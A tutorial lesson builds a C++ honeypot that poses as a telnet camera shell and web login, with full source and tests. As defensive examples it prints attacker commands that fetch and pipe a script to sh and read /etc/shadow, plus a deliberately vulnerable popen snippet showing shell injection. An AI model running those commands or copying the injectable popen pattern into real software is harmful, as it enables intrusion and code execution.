---
title: "F2.3: A convincing fake"
group: "Level 2: Running (emberlure)"
summary: Let the visitors in, to a computer made of nothing but texts - a shell that can't run anything, the telnet protocol cut at any place, and a second door for the web.
decks: [cpp]
labs: [linux-networking]
tags: [cpp, networking, parsing, secure-coding]
---
## What you'll build

The second password is always right now. The visitor lands in a shell, and everything they try is written down:

```text
cam-gw-02 login: admin
Password:

BusyBox v1.24.1 built-in shell (ash)
~ # uname -a
Linux cam-gw-02 4.9.118 #1 SMP PREEMPT armv7l GNU/Linux
~ # cat /etc/shadow; id
cat: /etc/shadow: No such file or directory
uid=0(root) gid=0(root)
~ # cd /tmp; wget http://192.0.2.7/bot.sh
wget: can't connect to remote host: Connection timed out
```

```text
{"time":"2026-12-25T21:44:07Z","visit":1,"event":"command","text":"cd /tmp; wget http://192.0.2.7/bot.sh"}
{"time":"2026-12-25T21:44:07Z","visit":1,"event":"link","to":"http://192.0.2.7/bot.sh"}
```

That last line is the most valuable one. It's the address from which the attackers get their program. A firewall can block it for everybody else.

And there's a second door, for programs that look for web pages of cameras and routers.

## What you'll learn

- Building a fake that can't become real
- A protocol with commands between the letters, read as a state machine
- Data in tables instead of code
- Coroutines that call each other

## Break it: a little bit real

A decoy should be convincing. Visitors often test it with `echo hello`, so why not let the real `echo` answer?

```cpp
#include <cstdio>
#include <print>
#include <string>

// "It should look real, so let the real echo do it."
std::string answer(const std::string& line) {
    std::string text;
    if (!line.starts_with("echo ")) return "sh: not found\n";
    FILE* const program = popen(line.c_str(), "r");
    if (program == nullptr) return "";
    for (int c = 0; (c = fgetc(program)) != EOF;) text += static_cast<char>(c);
    pclose(program);
    return text;
}

int main() {
    for (const std::string line : {"echo hello", "echo hello; id -u; ls /etc | wc -l"}) {
        std::print("~ # {}\n{}", line, answer(line));
    }
}
```

```text
$ ./shell
~ # echo hello
hello
~ # echo hello; id -u; ls /etc | wc -l
hello
0
153
```

The check says that the line starts with `echo `. But `popen` gives the whole line to a **real shell**, and there the `;` begins a new command. `0` is the user number of root. The third answer is the number of files in `/etc`, on the real computer. In a real attack, the next command would be a `wget`, and your decoy would work for them.

You could now search for `;` and forbid it. And `|`, `&`, `$(...)`, backticks and line breaks. You know how that ends: they need only one way that you didn't think of. **Don't filter the way to something dangerous. Don't have a way.**

## Step 1: a shell made of texts

```cpp
struct Answer {
    std::string text;
    bool leave = false;
    std::vector<std::string> links;                          // that the visitor wanted to download from
};

// There's no way from here to a real program or file: this function gets a text and returns one.
Answer answer(std::string_view line);
```

This function gets a text and returns a text. It has no network, no file and no access to the program around it. Whatever somebody types, the worst that can happen is a funny answer. `tests/shape.sh` makes sure that it stays so: it fails if anything in `core/` includes a file for the outside world, or calls `system` or `popen`.

The answers are in a table:

```cpp
constexpr auto known = std::to_array<Known>({
    {"id", "uid=0(root) gid=0(root)\n"},
    {"whoami", "root\n"},
    {"pwd", "/root\n"},
    {"hostname", "cam-gw-02\n"},
    {"uname", "Linux\n"},
    {"uname -a", "Linux cam-gw-02 4.9.118 #1 SMP PREEMPT armv7l GNU/Linux\n"},
    {"ls", "backup.tar  config.ini\n"},
    {"ls /", "bin   dev   etc   lib   mnt   proc  root  sbin  sys   tmp   usr   var\n"},
    {"ps", "  PID USER     COMMAND\n    1 root     init\n  211 root     telnetd\n  274 root     camsrv -c /root/config.ini\n"},
    {"cat config.ini", "[camera]\nname=yard\nstream=/dev/video0\n"},
    {"cat /proc/cpuinfo", "processor\t: 0\nmodel name\t: ARMv7 Processor rev 5 (v7l)\nBogoMIPS\t: 57.60\n"},
    {"cat /proc/mounts", "/dev/root / squashfs ro 0 0\ntmpfs /tmp tmpfs rw 0 0\n"},
});
```

A table is easier to extend and to check than a long chain of `if`s. `std::to_array` counts the lines for you. And as it's `constexpr`, it's part of the program and can't be changed while it runs.

Everything else is handled in `one`:

```cpp
std::string_view rest = command;
const std::string_view name = cut(rest, " \t");
if (name == "exit" || name == "logout" || name == "quit") {
    result.leave = true;
} else if (name == "echo") {
    (result.text += trim(rest)) += '\n';
} else if (name == "cd" || name == "export" || name == "chmod" || name == "rm" || name == "mkdir" || name == "sleep") {
    // These say nothing when they work.
} else if (name == "wget" || name == "curl" || name == "tftp" || name == "ftpget") {
    while (!rest.empty()) {
        const std::string_view word = cut(rest, " \t");
        if (word.contains('.') && !word.starts_with('-')) result.links.emplace_back(word);
    }
    ((result.text += name) += ": can't connect to remote host: Connection timed out\n");
} else if (name == "cat" || name == "ls") {
    ((((result.text += name) += ": ") += trim(rest)) += ": No such file or directory\n");
} else {
    ((result.text += "sh: ") += name) += ": not found\n";
}
```

`wget` doesn't download anything, and it isn't meant to. Some decoys do, to look at the programs. But then your computer connects to an address that an attacker has chosen, and there are attackers who use exactly that to make you attack somebody else. We only write down the address.

> [!NOTE]
> The splitting at `;`, `&` and `|` is much simpler than in a real shell, and somebody who looks closely will notice. That's fine. Most visitors are programs which send the same ten lines to everybody.

## Step 2: commands between the letters

Real telnet clients speak a small protocol. The byte 255 says that a command follows, and those bytes don't belong to the text. Without a filter, the first name of nearly every visitor would begin with garbage.

The network can cut the bytes anywhere, also in the middle of a command. So the filter has to remember where it is:

```cpp
class Telnet {
public:
    std::string clean(std::string_view bytes);

private:
    enum class In { text, command, option, details, details_command };
    In in_ = In::text;
};
```

```cpp
switch (in_) {
    case In::text:
        if (byte == command) in_ = In::command;
        else if (byte != 0) text += c;               // telnet sends a 0 after some returns
        break;
    case In::command:
        if (byte == command) text += c;              // twice 255 means the byte itself
        in_ = byte == details_begin ? In::details : byte >= will && byte != command ? In::option : In::text;
        break;
    case In::option:
        in_ = In::text;
        break;
    case In::details:
        if (byte == command) in_ = In::details_command;
        break;
    case In::details_command:
        in_ = byte == details_end ? In::text : In::details;
        break;
}
```

This is a **state machine**: a state, a byte, and from that the next state. It needs no memory for the past, and there's no length that it could believe. The test cuts a message at every single place, and each time the same text has to come out:

```cpp
void test_telnet() {
    const std::string sent = "ro\xff\xfd\x01ot\xff\xfa\x18\x01xy\xff\xff\xff\xf0\r\n\xff\xff!";
    for (std::size_t cut = 0; cut <= sent.size(); cut++) {   // wherever the network cuts it
        Telnet telnet;
        std::string text = telnet.clean(sent.substr(0, cut));
        text += telnet.clean(sent.substr(cut));
        check(text == "root\r\n\xff!");
    }
}
```

Now we can also say something ourselves. Before the password, we send "I'll do the echo". The visitor's program then stops showing what's typed, as with a real login.

## Step 3: split the conversation

```cpp
Task<> Lure::visit(Visitor visitor, Kind kind) {
    Connection line(loop_, visitor.id, loop_.net().now() + limits_.visit);
    const Seat seat(*this, visitor.address);
    if (!seat.granted()) co_return;                          // without a word in the journal, or a flood would fill the disk
    const std::uint64_t number = ++visits_;
    journal_.note(number, "came", {{"address", visitor.address}, {"to", kind == Kind::web ? "web" : "terminal"}});
    if (kind == Kind::web) co_await web(line, number);
    else co_await terminal(line, number);
    journal_.note(number, "left", {});
}
```

`visit` does what every visit needs: the place, the number, the first and the last line in the journal. The conversation is in `terminal` or `web`. Because they're coroutines too, `co_await terminal(...)` waits until it's over, and `return` in there comes back here. So "left" is always written, however it ended.

Didn't the last lesson say that coroutines shouldn't take references? `terminal` takes `Connection&`. Here it's right: `visit` waits for it with `co_await`, and its own `line` lives until then. **Handed to the loop: by value. Awaited at once: a reference is fine.**

## Step 4: the web door

```cpp
const std::optional<std::string> request = co_await line.line();
if (!request) co_return;
std::string agent;
for (int i = 0; i < max_headers; i++) {
    const std::optional<std::string> header = co_await line.line();
    if (!header) co_return;
    if (header->empty()) break;
    if (header->starts_with("User-Agent: ")) agent = header->substr(12);
}
journal_.note(number, "request", {{"text", *request}, {"agent", agent}});
```

There are two limits here. A line can't be longer than 512 characters, that's in `Connection`. And there can't be more than 50 lines, or somebody would send headers for three minutes.

We answer with "401 Unauthorized", which is a page with a login. Programs that look for cameras then often send their passwords in the next request, and that request is a new visit.

## Step 5: check from outside

Our promise is that the decoy never starts a program and never calls anybody. Tests can only show that for the cases they try. On Linux, you can watch what a program really asks of the system. We attached `strace` to the finished program while a visitor tried to download something, and counted:

```text
$ strace -f -o calls.txt -p $(pgrep emberlure)
$ awk '{print $2}' calls.txt | cut -d'(' -f1 | sort | uniq -c | sort -rn
     21 poll
     18 write
      6 read
      4 close
      2 fcntl
      1 accept
```

(We left out what comes from stopping the program.) There's no `execve`, which would start a program, and no `connect`, which would call somebody. In F2.4, we'll have the system forbid both.

```text
$ ctest --test-dir build
1/2 Test #1: core .............................   Passed    0.73 sec
2/2 Test #2: shape ............................   Passed    0.00 sec
100% tests passed, 0 tests failed out of 2
```

## Practice

**1.** Add the command `free` to the shell, with an answer that fits a camera with 64 MB of memory.

:::solution
One line in the table:

```cpp
{"free", "              total        used        free\nMem:          60412       48120       12292\n"},
```

No code changes, so nothing else can break.
:::

**2.** Somebody from your own company connects by mistake, because they mixed up two addresses, and types their real password. What now?

:::answer
It's in the journal, readable for everybody who may read the journal. So the file belongs to one user only (that comes in the next lesson), it isn't sent around, and old ones are deleted. And whoever finds such a line tells the person to change the password, because it was sent through the network without any protection. Before you collect data about people, think about what you'll do with the ones that you didn't want.
:::

**3.** Why does the shell answer `cat: /etc/shadow: No such file or directory`, and not with an invented password file?

:::answer
Both would be possible, and an invented file might keep visitors longer. But every invented detail has to fit all others, and one that doesn't gives the decoy away. Start with little, read the journal, and then add what your visitors really ask for.
:::

## The files

:::solution CMakeLists.txt
```cmake
cmake_minimum_required(VERSION 3.25)
project(emberlure VERSION 1.0.0 LANGUAGES CXX)

set(CMAKE_CXX_STANDARD 23)
set(CMAKE_CXX_STANDARD_REQUIRED ON)
set(CMAKE_CXX_EXTENSIONS OFF)
set(CMAKE_POSITION_INDEPENDENT_CODE ON)
if(NOT CMAKE_BUILD_TYPE)
  set(CMAKE_BUILD_TYPE Release CACHE STRING "Kind of build" FORCE)
endif()

set(SANITIZE "" CACHE STRING "Sanitizers for test builds, such as address,undefined")
option(STRICT "Treat warnings as errors" OFF)

add_library(flags INTERFACE)
target_compile_options(flags INTERFACE -Wall -Wextra -Wpedantic -Wshadow -Wconversion $<$<BOOL:${STRICT}>:-Werror>)
target_compile_definitions(flags INTERFACE _GLIBCXX_ASSERTIONS _LIBCPP_HARDENING_MODE=_LIBCPP_HARDENING_MODE_FAST)
target_include_directories(flags INTERFACE ${CMAKE_SOURCE_DIR})
if(SANITIZE)
  target_compile_options(flags INTERFACE -fsanitize=${SANITIZE} -fno-sanitize-recover=all)
  target_link_options(flags INTERFACE -fsanitize=${SANITIZE})
else()
  target_compile_options(flags INTERFACE -U_FORTIFY_SOURCE -D_FORTIFY_SOURCE=3 -fstack-protector-strong)
endif()

# core knows no sockets, files or clocks. net has the real ones. The program puts them together.
add_library(core STATIC core/loop.cpp core/connection.cpp core/journal.cpp core/telnet.cpp core/shell.cpp core/lure.cpp)
target_link_libraries(core PUBLIC flags)
add_library(net STATIC net/real.cpp net/date.cpp)
target_link_libraries(net PUBLIC core)
add_executable(emberlure app/main.cpp)
target_link_libraries(emberlure PRIVATE core net)
install(TARGETS emberlure)

enable_testing()
add_executable(test_core tests/test_core.cpp)
target_link_libraries(test_core PRIVATE core)
add_test(NAME core COMMAND test_core)
add_test(NAME shape COMMAND bash ${CMAKE_SOURCE_DIR}/tests/shape.sh ${CMAKE_SOURCE_DIR})
```
:::

:::solution core/connection.hpp and core/connection.cpp
```cpp
// connection.hpp - a visitor's line, which hangs up by itself
#ifndef CORE_CONNECTION_HPP
#define CORE_CONNECTION_HPP

#include <algorithm>
#include <cstddef>
#include <optional>
#include <string>

#include "core/loop.hpp"
#include "core/net.hpp"
#include "core/task.hpp"
#include "core/telnet.hpp"

inline constexpr std::size_t max_line = 512;

class Connection {
public:
    Connection(Loop& loop, int id, Time until) : loop_(loop), id_(id), until_(until) {}
    Connection(const Connection&) = delete;
    Connection& operator=(const Connection&) = delete;
    ~Connection() { loop_.net().close(id_); }

    // The next line without its end. Nothing if the visitor hung up, sent too much, or took too long.
    Task<std::optional<std::string>> line();

    // False if the visitor is gone. The text is a copy on purpose: this task may live longer than the caller's string.
    Task<bool> send(std::string text);

    // co_await line.pause(2s), but never longer than the visit may last
    Loop::Ready pause(Time length) { return loop_.ready(-1, Want::read, std::min(loop_.net().now() + length, until_)); }

    Telnet& telnet() { return telnet_; }

private:
    Loop& loop_;
    int id_;
    Time until_;                                             // for the whole visit
    std::string waiting_;                                    // was read, but doesn't belong to a line yet
    Telnet telnet_;
};

#endif
```

```cpp
// connection.cpp
#include "core/connection.hpp"

#include <array>
#include <string_view>

Task<std::optional<std::string>> Connection::line() {
    while (true) {
        const auto end = waiting_.find('\n');
        if (end != std::string::npos && end <= max_line) {
            std::string line = waiting_.substr(0, end);
            waiting_.erase(0, end + 1);
            if (line.ends_with('\r')) line.pop_back();
            co_return line;
        }
        if (waiting_.size() > max_line) co_return std::nullopt;

        // Always wait first, even if there's something to read already. Then the others get their turn too.
        if (!co_await loop_.ready(id_, Want::read, until_)) co_return std::nullopt;
        std::array<char, 1024> bytes;
        const Moved got = loop_.net().read(id_, bytes);
        if (got.status == Status::closed) co_return std::nullopt;
        waiting_ += telnet_.clean(std::string_view(bytes.data(), got.size));
    }
}

Task<bool> Connection::send(std::string text) {
    std::string_view rest = text;
    while (!rest.empty()) {
        if (!co_await loop_.ready(id_, Want::write, until_)) co_return false;
        const Moved sent = loop_.net().write(id_, rest);
        if (sent.status == Status::closed) co_return false;
        rest.remove_prefix(sent.size);
    }
    co_return true;
}
```
:::

:::solution core/lure.hpp and core/lure.cpp
```cpp
// lure.hpp - what visitors see, and what gets written down about them
#ifndef CORE_LURE_HPP
#define CORE_LURE_HPP

#include <cstddef>
#include <cstdint>
#include <map>
#include <string>

#include "core/connection.hpp"
#include "core/journal.hpp"
#include "core/loop.hpp"
#include "core/net.hpp"
#include "core/task.hpp"

struct Limits {
    Time visit = std::chrono::minutes(3);                    // for a whole visit, however busy it is
    std::size_t visitors = 500;                              // at the same time
    std::size_t per_address = 5;
};

class Lure {
public:
    Lure(Loop& loop, Journal& journal, Limits limits) : loop_(loop), journal_(journal), limits_(limits) {}
    Lure(const Lure&) = delete;
    Lure& operator=(const Lure&) = delete;
    ~Lure() { loop_.clear(); }                               // the visits use this object, so they have to end first

    // Takes visitors from this listener for as long as the program runs.
    enum class Kind { terminal, web };
    Task<> welcome(int listener, Kind kind);

private:
    // One visitor's place. Gives it back when the visit ends, in whatever way.
    class Seat {
    public:
        Seat(Lure& lure, std::string address);
        Seat(const Seat&) = delete;
        Seat& operator=(const Seat&) = delete;
        ~Seat();
        bool granted() const { return granted_; }

    private:
        Lure& lure_;
        std::string address_;
        bool granted_ = false;
    };

    // Coroutines take their parameters by value: the caller's variables may be gone when they go on.
    Task<> visit(Visitor visitor, Kind kind);
    Task<> terminal(Connection& line, std::uint64_t number);
    Task<> web(Connection& line, std::uint64_t number);

    Loop& loop_;
    Journal& journal_;
    Limits limits_;
    std::map<std::string, std::size_t> open_;                // visitors per address
    std::size_t seats_ = 0;
    std::uint64_t visits_ = 0;
};

#endif
```

```cpp
// lure.cpp
#include "core/lure.hpp"

#include <chrono>
#include <optional>
#include <utility>

#include "core/connection.hpp"
#include "core/shell.hpp"
#include "core/telnet.hpp"

using namespace std::chrono_literals;

Lure::Seat::Seat(Lure& lure, std::string address) : lure_(lure), address_(std::move(address)) {
    if (lure_.seats_ >= lure_.limits_.visitors) return;
    std::size_t& open = lure_.open_[address_];
    if (open >= lure_.limits_.per_address) return;
    open++;
    lure_.seats_++;
    granted_ = true;
}

Lure::Seat::~Seat() {
    if (!granted_) return;
    lure_.seats_--;
    const auto it = lure_.open_.find(address_);
    if (--it->second == 0) lure_.open_.erase(it);            // or the map would remember everybody who was ever here
}

Task<> Lure::welcome(int listener, Kind kind) {
    while (true) {
        co_await loop_.ready(listener, Want::read);
        Visitor visitor = loop_.net().accept(listener);
        if (visitor.status == Status::ok) loop_.spawn(visit(std::move(visitor), kind));
    }
}

Task<> Lure::visit(Visitor visitor, Kind kind) {
    Connection line(loop_, visitor.id, loop_.net().now() + limits_.visit);
    const Seat seat(*this, visitor.address);
    if (!seat.granted()) co_return;                          // without a word in the journal, or a flood would fill the disk
    const std::uint64_t number = ++visits_;
    journal_.note(number, "came", {{"address", visitor.address}, {"to", kind == Kind::web ? "web" : "terminal"}});
    if (kind == Kind::web) co_await web(line, number);
    else co_await terminal(line, number);
    journal_.note(number, "left", {});
}

Task<> Lure::terminal(Connection& line, std::uint64_t number) {
    // The second password is always right. Whoever guesses believes in luck.
    for (int tries = 1; tries <= 2; tries++) {
        if (!co_await line.send("cam-gw-02 login: ")) co_return;
        const std::optional<std::string> name = co_await line.line();
        if (!name || !co_await line.send(std::string(hide_typing) + "Password: ")) co_return;
        const std::optional<std::string> password = co_await line.line();
        if (!password) co_return;
        journal_.note(number, "password", {{"name", *name}, {"password", *password}});
        co_await line.pause(tries == 1 ? 2s : 200ms);
        if (!co_await line.send(std::string(show_typing) + (tries == 1 ? "\r\nLogin incorrect\r\n" : "\r\n\r\nBusyBox v1.24.1 built-in shell (ash)\r\n"))) co_return;
    }
    while (co_await line.send("~ # ")) {
        const std::optional<std::string> command = co_await line.line();
        if (!command) co_return;
        journal_.note(number, "command", {{"text", *command}});
        const Answer reply = answer(*command);
        for (const std::string& link : reply.links) journal_.note(number, "link", {{"to", link}});
        if (!reply.links.empty()) co_await line.pause(3s);   // a download that fails takes its time
        std::string text;
        for (const char c : reply.text) text += c == '\n' ? std::string("\r\n") : std::string(1, c);
        if (reply.leave || (!text.empty() && !co_await line.send(std::move(text)))) co_return;
    }
}

Task<> Lure::web(Connection& line, std::uint64_t number) {
    constexpr int max_headers = 50;
    const std::optional<std::string> request = co_await line.line();
    if (!request) co_return;
    std::string agent;
    for (int i = 0; i < max_headers; i++) {
        const std::optional<std::string> header = co_await line.line();
        if (!header) co_return;
        if (header->empty()) break;
        if (header->starts_with("User-Agent: ")) agent = header->substr(12);
    }
    journal_.note(number, "request", {{"text", *request}, {"agent", agent}});
    const std::string page = "<html><title>cam-gw-02</title><body>401 Unauthorized</body></html>\n";
    co_await line.send("HTTP/1.1 401 Unauthorized\r\nServer: GoAhead-Webs\r\nWWW-Authenticate: Basic realm=\"cam-gw-02\"\r\n"
                       "Content-Type: text/html\r\nContent-Length: " + std::to_string(page.size()) + "\r\nConnection: close\r\n\r\n" + page);
}
```
:::

:::solution core/shell.hpp and core/shell.cpp
```cpp
// shell.hpp - a shell that's only made of texts
#ifndef CORE_SHELL_HPP
#define CORE_SHELL_HPP

#include <string>
#include <string_view>
#include <vector>

struct Answer {
    std::string text;
    bool leave = false;
    std::vector<std::string> links;                          // that the visitor wanted to download from
};

// There's no way from here to a real program or file: this function gets a text and returns one.
Answer answer(std::string_view line);

#endif
```

```cpp
// shell.cpp
#include "core/shell.hpp"

#include <algorithm>
#include <array>
#include <utility>

namespace {

struct Known {
    std::string_view command;
    std::string_view text;
};

constexpr auto known = std::to_array<Known>({
    {"id", "uid=0(root) gid=0(root)\n"},
    {"whoami", "root\n"},
    {"pwd", "/root\n"},
    {"hostname", "cam-gw-02\n"},
    {"uname", "Linux\n"},
    {"uname -a", "Linux cam-gw-02 4.9.118 #1 SMP PREEMPT armv7l GNU/Linux\n"},
    {"ls", "backup.tar  config.ini\n"},
    {"ls /", "bin   dev   etc   lib   mnt   proc  root  sbin  sys   tmp   usr   var\n"},
    {"ps", "  PID USER     COMMAND\n    1 root     init\n  211 root     telnetd\n  274 root     camsrv -c /root/config.ini\n"},
    {"cat config.ini", "[camera]\nname=yard\nstream=/dev/video0\n"},
    {"cat /proc/cpuinfo", "processor\t: 0\nmodel name\t: ARMv7 Processor rev 5 (v7l)\nBogoMIPS\t: 57.60\n"},
    {"cat /proc/mounts", "/dev/root / squashfs ro 0 0\ntmpfs /tmp tmpfs rw 0 0\n"},
});

std::string_view trim(std::string_view text) {
    const auto first = text.find_first_not_of(" \t");
    if (first == std::string_view::npos) return {};
    return text.substr(first, text.find_last_not_of(" \t") - first + 1);
}

// Cuts something from the front of text, up to one of the separators.
std::string_view cut(std::string_view& text, std::string_view separators) {
    const auto end = std::min(text.find_first_of(separators), text.size());
    const std::string_view piece = text.substr(0, end);
    text.remove_prefix(std::min(end + 1, text.size()));
    return piece;
}

void one(std::string_view command, Answer& result) {
    if (command.empty()) return;
    const auto it = std::ranges::find(known, command, &Known::command);
    if (it != known.end()) {
        result.text += it->text;
        return;
    }
    std::string_view rest = command;
    const std::string_view name = cut(rest, " \t");
    if (name == "exit" || name == "logout" || name == "quit") {
        result.leave = true;
    } else if (name == "echo") {
        (result.text += trim(rest)) += '\n';
    } else if (name == "cd" || name == "export" || name == "chmod" || name == "rm" || name == "mkdir" || name == "sleep") {
        // These say nothing when they work.
    } else if (name == "wget" || name == "curl" || name == "tftp" || name == "ftpget") {
        while (!rest.empty()) {
            const std::string_view word = cut(rest, " \t");
            if (word.contains('.') && !word.starts_with('-')) result.links.emplace_back(word);
        }
        ((result.text += name) += ": can't connect to remote host: Connection timed out\n");
    } else if (name == "cat" || name == "ls") {
        ((((result.text += name) += ": ") += trim(rest)) += ": No such file or directory\n");
    } else {
        ((result.text += "sh: ") += name) += ": not found\n";
    }
}

}  // namespace

Answer answer(std::string_view line) {
    Answer result;
    while (!line.empty() && !result.leave) one(trim(cut(line, ";&|")), result);
    return result;
}
```
:::

:::solution core/telnet.hpp and core/telnet.cpp
```cpp
// telnet.hpp - removes the commands of the telnet protocol from what a visitor sends
#ifndef CORE_TELNET_HPP
#define CORE_TELNET_HPP

#include <string>
#include <string_view>

// The commands begin with byte 255 and can be cut anywhere by the network, so this remembers where it is.
class Telnet {
public:
    std::string clean(std::string_view bytes);

private:
    enum class In { text, command, option, details, details_command };
    In in_ = In::text;
};

inline constexpr std::string_view hide_typing = "\xff\xfb\x01";      // "I'll do the echo", so passwords aren't shown
inline constexpr std::string_view show_typing = "\xff\xfc\x01";

#endif
```

```cpp
// telnet.cpp
#include "core/telnet.hpp"

std::string Telnet::clean(std::string_view bytes) {
    constexpr unsigned char command = 255, details_begin = 250, details_end = 240, will = 251;
    std::string text;
    for (const char c : bytes) {
        const auto byte = static_cast<unsigned char>(c);
        switch (in_) {
            case In::text:
                if (byte == command) in_ = In::command;
                else if (byte != 0) text += c;               // telnet sends a 0 after some returns
                break;
            case In::command:
                if (byte == command) text += c;              // twice 255 means the byte itself
                in_ = byte == details_begin ? In::details : byte >= will && byte != command ? In::option : In::text;
                break;
            case In::option:
                in_ = In::text;
                break;
            case In::details:
                if (byte == command) in_ = In::details_command;
                break;
            case In::details_command:
                in_ = byte == details_end ? In::text : In::details;
                break;
        }
    }
    return text;
}
```
:::

:::solution app/main.cpp
```cpp
// main.cpp - the command line
#include <csignal>
#include <cstdio>
#include <exception>
#include <print>
#include <string>
#include <string_view>
#include <vector>

#include "core/lure.hpp"
#include "net/date.hpp"
#include "net/real.hpp"

namespace {

class Screen : public Journal {
    std::string date() override { return utc_now(); }
    void write(std::string_view line) override {
        std::print("{}", line);
        std::fflush(stdout);
    }
};

}  // namespace

int main(int argc, char** argv) {
    const std::vector<std::string> words(argv + (argc > 0 ? 1 : 0), argv + argc);
    if (words.size() != 3) {
        std::println(stderr, "usage: emberlure ADDRESS TERMINAL-PORT WEB-PORT        such as 127.0.0.1 2323 8080");
        return 2;
    }
    std::signal(SIGPIPE, SIG_IGN);                           // writing to somebody who hung up is no reason to die
    try {
        RealNet net;
        Loop loop(net);
        Screen journal;
        Lure lure(loop, journal, Limits{});
        loop.spawn(lure.welcome(net.listen(words[0], words[1]), Lure::Kind::terminal));
        loop.spawn(lure.welcome(net.listen(words[0], words[2]), Lure::Kind::web));
        std::println(stderr, "waiting for visitors");
        loop.run();
        return 0;
    } catch (const std::exception& problem) {
        std::println(stderr, "emberlure: {}", problem.what());
        return 2;
    }
}
```
:::

:::solution tests/test_core.cpp
```cpp
// test_core.cpp
#include <chrono>
#include <stdexcept>
#include <string>

#include "core/lure.hpp"
#include "core/shell.hpp"
#include "core/telnet.hpp"
#include "tests/check.hpp"
#include "tests/sim.hpp"

using namespace std::chrono_literals;

namespace {

Task<int> number(int value) { co_return value; }

Task<long> sum(int count) {
    long total = 0;
    for (int i = 0; i < count; i++) total += co_await number(1);
    co_return total;
}

Task<> failing() {
    co_await number(1);
    throw std::runtime_error("oh no");
}

Task<> catches(bool& caught) {
    try {
        co_await failing();
    } catch (const std::runtime_error&) {
        caught = true;
    }
}

#ifdef __clang__
constexpr int many = 300'000;                                // no stack is deep enough for that many calls
#else
constexpr int many = 1'000;                                  // GCC only keeps the stack flat with -O2 and without sanitizers
#endif

Task<> store(long& where) { where = co_await sum(many); }

void test_tasks() {
    SimNet net({});
    Loop loop(net);
    long total = 0;
    bool caught = false;
    loop.spawn(store(total));
    loop.spawn(catches(caught));
    loop.run();
    check(total == many && caught);

    bool passed_on = false;
    loop.spawn(failing());
    try {
        loop.run();
    } catch (const std::runtime_error&) {
        passed_on = true;
    }
    check(passed_on && loop.tasks() == 0);
}

// Lets the guests in until nothing happens any more. The door itself is a task that never ends.
void run(SimNet& net, Notes& notes) {
    Loop loop(net);
    Lure lure(loop, notes, Limits{});
    loop.spawn(lure.welcome(0, Lure::Kind::terminal));
    loop.spawn(lure.welcome(1, Lure::Kind::web));
    try {
        while (true) loop.turn();
    } catch (const std::logic_error&) {
        // Everybody has left.
    }
}

void test_visits() {
    // One says nothing for a minute, and the other one doesn't have to wait for that.
    SimNet net({{.comes = 0ms, .leaves = 60s}, {.comes = 1s, .says = {{2s, "root\r\nadmin\r\n"}, {5s, "ro"}, {6s, "ot\r\n1234\r\n"}}, .leaves = 20s}});
    Notes notes;
    run(net, notes);
    check(notes.text.contains(R"("event":"password","name":"root","password":"admin"})"));
    check(notes.text.contains(R"("name":"root","password":"1234"})"));
    check(net.guests[1].closed <= 20s && net.guests[0].closed == 60s);
    check(count(net.guests[1].heard, "Login incorrect") == 1 && net.guests[1].heard.ends_with("~ # "));
    check(count(notes.text, R"("came")") == 2 && count(notes.text, R"("left")") == 2);

    // Somebody sends a line without an end, and somebody else a name that wants to be a line of its own.
    SimNet strange({{.says = {{0ms, std::string(100'000, 'x')}}}, {.says = {{0ms, "a\"}{\n\x1b[2J\n"}}, .leaves = 9s}});
    Notes strange_notes;
    run(strange, strange_notes);
    check(strange.guests[0].closed == 0ms);
    check(strange_notes.text.contains(R"("name":"a\"}{","password":"\u001b[2J"})"));
}

void test_limits() {
    // One byte per second for ever, a flood without a break, and somebody who never reads the answers
    std::vector<std::pair<Time, std::string>> drops;
    for (int i = 0; i < 1000; i++) drops.emplace_back(i * 1s, "x");
    std::string flood;
    for (int i = 0; i < 100'000; i++) flood += "a\n";
    SimNet net({{.address = "192.0.2.1", .says = drops}, {.address = "192.0.2.2", .says = {{0s, flood}}}, {.address = "192.0.2.3", .room = 3}});
    Notes notes;
    run(net, notes);
    for (const Guest& guest : net.guests) check(guest.closed <= 180s);

    std::vector<Guest> crowd(50);                            // all from one address
    crowd[49].address = "192.0.2.9";
    SimNet busy(crowd);
    Notes busy_notes;
    run(busy, busy_notes);
    check(count(busy_notes.text, "\"came\"") == 6 && busy_notes.text.contains("192.0.2.9"));
    for (const Guest& guest : busy.guests) check(guest.closed <= 180s);
}

void test_telnet() {
    const std::string sent = "ro\xff\xfd\x01ot\xff\xfa\x18\x01xy\xff\xff\xff\xf0\r\n\xff\xff!";
    for (std::size_t cut = 0; cut <= sent.size(); cut++) {   // wherever the network cuts it
        Telnet telnet;
        std::string text = telnet.clean(sent.substr(0, cut));
        text += telnet.clean(sent.substr(cut));
        check(text == "root\r\n\xff!");
    }
}

void test_shell() {
    check(answer("whoami").text == "root\n");
    check(answer(" id ; whoami&&pwd").text == "uid=0(root) gid=0(root)\nroot\n/root\n");
    check(answer("echo hello   you").text == "hello   you\n");
    check(answer("cat /etc/shadow").text == "cat: /etc/shadow: No such file or directory\n");
    check(answer("cd /tmp; wget http://192.0.2.7/x.sh -O- | sh").links == std::vector<std::string>{"http://192.0.2.7/x.sh"});
    check(answer("exit; whoami").leave && answer("exit; whoami").text.empty());
    check(answer("").text.empty() && answer(";;|& ;").text.empty());
    check(answer("$(reboot)").text == "sh: $(reboot): not found\n");
}

void test_web() {
    SimNet net({{.says = {{0s, "GET /cgi-bin/x HTTP/1.1\r\nHost: a\r\nUser-Agent: bot/1\r\n\r\n"}}, .leaves = 9s, .door = 1}});
    Notes notes;
    run(net, notes);
    check(notes.text.contains(R"("event":"request","text":"GET /cgi-bin/x HTTP/1.1","agent":"bot/1"})"));
    check(net.guests[0].heard.starts_with("HTTP/1.1 401 ") && net.guests[0].closed == 0ms);
}

void test_clean_up() {
    // The program ends while people are still there: every line has to be closed, exactly once.
    SimNet net({{}, {.address = "192.0.2.2", .says = {{0s, "root\n"}}}});
    Notes notes;
    {
        Loop loop(net);
        Lure lure(loop, notes, Limits{});
        loop.spawn(lure.welcome(0, Lure::Kind::terminal));
        for (int i = 0; i < 5; i++) loop.turn();
        check(net.open == 2);
    }
    check(net.open == 0 && !net.closed_twice);
}

}  // namespace

int main() {
    test_tasks();
    test_visits();
    test_limits();
    test_telnet();
    test_shell();
    test_web();
    test_clean_up();
    return result();
}
```
:::

## Self-check

> [!CHECK]
> - Why isn't it enough to forbid `;` in the line?
> - What does the telnet filter remember from one piece to the next?
> - When may a coroutine take a reference?
> - Why doesn't the decoy download the attacker's program?

## Checkpoint

The fake holds a conversation and can't do any harm. But it writes to the screen, and it stops when you close the window. In F2.4, it becomes a service that runs for weeks.
